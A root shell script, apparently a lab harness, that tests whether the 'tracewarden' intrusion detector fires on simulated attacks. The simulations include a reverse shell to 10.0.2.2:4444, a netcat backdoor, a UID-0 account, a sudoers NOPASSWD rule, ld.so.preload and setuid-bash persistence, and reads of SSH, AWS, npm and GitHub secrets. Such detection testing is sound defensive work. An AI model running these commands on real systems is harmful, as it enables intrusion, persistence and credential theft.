# guest.sh PART : run as root in the machine
export LC_ALL=C.UTF-8; T=tracewarden
count(){ $T status --json 2>/dev/null | jq -r --arg r "$1" '[.rules.rules[]|select(.id==$r)|.alerts+.held_back]|add//0'; }
# try RULE "what" command… : the command, then the rule must fire within 40 s
try(){ local rule=$1 what=$2 before t now; shift 2; before=$(count $rule); t=$(date +%s%N); "$@" >/tmp/o 2>&1
  for i in $(seq 90); do now=$(count $rule); if [ "${now:-0}" -gt "${before:-0}" ]; then printf 'OK    %s  %5.1f s  %s\n' $rule $(( ($(date +%s%N)-t)/100000000 ))e-1 "$what"; return; fi; sleep .4; done
  echo "MISS  $rule  $what  [$(head -c 200 /tmp/o | tr '\n' ' ')]"; }
a(){ runuser -l alice -c "$1"; }
latest(){ $T status --json | jq -r '.alerts.latest[]|"  \(.time[11:19]) \(.severity) \(.feature) \(.title) | \([.key[],.values[]]|map(.value|if type=="object" then (to_entries[0].value|tostring) else tostring end)|join(", "))"'; }
fired(){ $T status --json | jq -r '.rules.rules[]|select(.alerts+.held_back>0)|"  \(.id) \(.alerts) alerts, \(.held_back) held back"'; }
cost(){ for s in tw-core tw-sensor tw-act; do echo "  $s cpu $(( $(systemctl show -p CPUUsageNSec --value $s)/1000000 )) ms, memory $(( $(systemctl show -p MemoryCurrent --value $s)/1048576 )) MB (its own $(( $(awk '$1=="anon"{print $2}' /sys/fs/cgroup/system.slice/$s.service/memory.stat)/1048576 )), files read $(( $(awk '$1=="file"{print $2}' /sys/fs/cgroup/system.slice/$s.service/memory.stat)/1048576 )), highest $(( $(systemctl show -p MemoryPeak --value $s)/1048576 ))), restarts $(systemctl show -p NRestarts --value $s)"; done; }
denied(){ ausearch -m avc,user_avc -ts boot 2>/dev/null | grep -E 'tw-|tracewarden' | head -${1:-10}; }
case $1 in
count) count $2;;
latest) latest;;
install)
  rpm -q tracewarden && exit; echo "installing"; ls /root/*.rpm; dnf -y install /root/*.rpm 2>&1 | tail -4; dnf -y -q install kernel-modules-$(uname -r) kernel-modules-extra-$(uname -r) v4l-utils >/dev/null 2>&1; usermod -aG tracewarden alice; sleep 4; systemctl is-active tw-core tw-sensor tw-act; getenforce; journalctl -u tw-core -u tw-sensor -u tw-act --no-pager -o cat | grep -vi " INFO " | head -20; $T status | head -14; $T profile;;
quiet) echo "alerts since the installation:"; latest; fired; cost; echo "refused by SELinux:"; denied;;
honest)
  a 'timeout 60 firefox --headless --screenshot /home/alice/x.png https://www.wikipedia.org' >/dev/null 2>&1; ls -la /home/alice/x.png
  a 'git clone -q --depth 1 https://github.com/psf/requests; python3 -m venv v && v/bin/pip install -q requests && v/bin/python -c "import requests;print(requests.get(\"https://example.com\").status_code)"'
  a 'mkdir -p web && cd web && npm init -y >/dev/null && npm install --silent express && ls node_modules | wc -l'
  a 'echo correct-horse | sudo -S -k true' ; dnf -y -q install htop >/dev/null 2>&1; a 'curl -sI https://example.com | head -1; ssh-keygen -q -t ed25519 -N "" -f ~/.ssh/id_ed25519; ls ~/.ssh'
  a 'mkdir -p ~/Documents ~/Pictures; for i in $(seq 60); do head -c 3000 /usr/share/dict/words > ~/Documents/note$i.txt 2>/dev/null || seq 900 > ~/Documents/note$i.txt; cp /home/alice/x.png ~/Pictures/p$i.png; done; cd ~ && zip -q docs.zip Documents/*; tar czf docs.tgz Documents'
  sleep 25; echo "alerts after normal use:"; latest; fired;;
tools)
  $T audit | head -40; echo ----; $T ports; echo ----; $T devices; echo ----; time $T hunt; echo ----; time $T verify | tail -30; echo ----; $T learn | head -8; $T learn TW-PRF-001 | head -3; $T pauses; $T bans;;
esac
[ "$1" = attack ] || exit 0
# Someone's files, that a thief looks for.
a 'mkdir -p ~/.aws ~/.config/gh ~/.local/share/keyrings ~/.local/bin ~/.cache; echo x > ~/.aws/credentials; echo x > ~/.npmrc; echo x > ~/.config/gh/hosts.yml; [ -e ~/.local/share/keyrings/login.keyring ] || echo x > ~/.local/share/keyrings/login.keyring'
a 'mkdir -p ~/.local/share/keyrings/v1; [ -e ~/.local/share/keyrings/v1/login.keyring ] || echo x > ~/.local/share/keyrings/v1/login.keyring'
useradd -m bob 2>/dev/null; ls -d /home/alice/.mozilla/firefox/*/ /home/alice/.config/mozilla/firefox/*/ 2>/dev/null | head -4; sleep 40
echo "== programs"
try TW-EXE-005 "a program in /tmp" a 'cp /usr/bin/id /tmp/tw-id && /tmp/tw-id'
try TW-EXE-011 "a program that is only in memory" a "python3 -c 'import os;f=os.memfd_create(\"x\");os.write(f,open(\"/usr/bin/id\",\"rb\").read());os.execve(f\"/proc/self/fd/{f}\",[\"id\"],{})'"
cd /root/lab && make -s -C /lib/modules/$(uname -r)/build M=/root/lab modules >/tmp/make.log 2>&1 || tail -5 /tmp/make.log; insmod lab.ko || true
try TW-EXE-002 "a flaw of the kernel gives root" a "bash -c 'echo 1 > /proc/tw-lab; exec /usr/bin/id'"; head -1 /tmp/o; rmmod lab
try TW-EXE-018 "a shell of root left in a home" bash -c 'cp /usr/bin/bash /home/alice/.x; chmod 4755 /home/alice/.x'; rm -f /home/alice/.x
try TW-EXE-010 "a program gets a right" bash -c 'cp /usr/bin/id /usr/local/bin/tw-id; setcap cap_net_raw+ep /usr/local/bin/tw-id'; rm -f /usr/local/bin/tw-id
try TW-EXE-008 "a library in every program" bash -c 'echo /usr/lib64/libm.so.6 > /etc/ld.so.preload'; rm -f /etc/ld.so.preload
try TW-EXE-009 "a service that starts by itself" bash -c 'printf "[Service]\nExecStart=/bin/true\n[Install]\nWantedBy=multi-user.target\n" > /etc/systemd/system/tw-lab.service'; rm -f /etc/systemd/system/tw-lab.service
echo "== accounts"
try TW-IDN-003 "a second root" useradd -o -u 0 -M tw-root; userdel -f tw-root 2>/dev/null
try TW-IDN-004 "a key that opens an account" bash -c 'mkdir -p /home/bob/.ssh; echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB000000000000000000000000000000000000000000 x" >> /home/bob/.ssh/authorized_keys; chown -R bob: /home/bob/.ssh'
try TW-IDN-014 "keys behind a link" bash -c 'useradd -m carol; mkdir /home/carol/.ssh; ln -s /home/bob/.ssh/authorized_keys /home/carol/.ssh/authorized_keys'
try TW-IDN-009 "the login checks" bash -c 'echo "# tw" >> /etc/pam.d/su'
try TW-IDN-015 "a rule of sudo" bash -c 'echo "bob ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/tw; chmod 440 /etc/sudoers.d/tw'; rm -f /etc/sudoers.d/tw
try TW-IDN-012 "wrong passwords to sudo" a 'for i in 1 2 3; do printf "a\nb\nc\n" | sudo -S -k true; done'
try TW-FIL-001 "a setting of sshd" bash -c 'echo "# tw" > /etc/ssh/sshd_config.d/99-tw.conf'
echo "== secrets"
try TW-FIL-014 "the SSH key" a 'cat ~/.ssh/id_ed25519 >/dev/null'
try TW-FIL-004 "the cookies of Firefox" a 'head -c1 $(find ~ -name cookies.sqlite -o -name key4.db | head -2) >/dev/null'
try TW-FIL-015 "the keyring" a 'cat ~/.local/share/keyrings/login.keyring >/dev/null'
try TW-FIL-015 "the keyring of Fedora 45" a 'head -c1 ~/.local/share/keyrings/v1/login.keyring >/dev/null'
try TW-FIL-016 "the token of npm" a 'cat ~/.npmrc >/dev/null'
try TW-FIL-017 "the token of GitHub" a 'cat ~/.config/gh/hosts.yml >/dev/null'
try TW-FIL-018 "the keys of AWS" a 'cat ~/.aws/credentials >/dev/null'
try TW-FIL-019 "a thief that takes all of it" a "python3 -c 'import os,glob;h=os.path.expanduser(\"~\");[open(h+p).read(1) for p in (\"/.ssh/id_ed25519\",\"/.npmrc\",\"/.aws/credentials\",\"/.config/gh/hosts.yml\")]'"
echo "== network"
try TW-NET-002 "a program that lets others in" a 'nohup python3 -m http.server 8765 >/dev/null 2>&1 &'
try TW-NET-017 "a backdoor that waits" a 'nohup ncat -lk 4445 >/dev/null 2>&1 &'
try TW-NET-004 "a shell that goes out" a "bash -c 'exec 3<>/dev/tcp/example.com/80'"
try TW-NET-018 "a program in a cache that goes out" a 'cp /usr/bin/curl ~/.cache/tw-tool; ~/.cache/tw-tool -sI https://example.com'
try TW-NET-019 "a program of one's own that goes out" a 'cp /usr/bin/curl ~/.local/bin/tw-own; ~/.local/bin/tw-own -sI https://example.com'
try TW-NET-020 "ncat goes out" a 'echo x | ncat -w 2 example.com 80'
try TW-EXE-004 "someone elsewhere has a shell" a "bash -c 'bash -i >& /dev/tcp/10.0.2.2/4444 0>&1' & sleep 6"
echo "== the microphone"; arecord -l | head -3
try TW-PHY-006 "a program listens" a 'timeout 5 arecord -q -D hw:0,0 -d 2 -f cd /tmp/r.wav'
modprobe vivid; sleep 8; try TW-PHY-006 "a program films with a webcam plugged in since" a 'timeout 6 v4l2-ctl -d /dev/video0 --stream-mmap --stream-count=30'
echo "== a site"
echo ok > /var/www/html/index.html; echo SECRET=x > /var/www/html/.env; mkdir -p /var/www/html/uploads; echo x > /var/www/html/uploads/c99.php; printf '#!/bin/bash\necho "Content-type: text/plain"; echo; echo hi\n' > /var/www/cgi-bin/x; chmod 755 /var/www/cgi-bin/x; restorecon -R /var/www; systemctl start httpd; firewall-cmd -q --add-service=http
try TW-EXE-003 "a web server starts a shell" curl -s http://127.0.0.1/cgi-bin/x
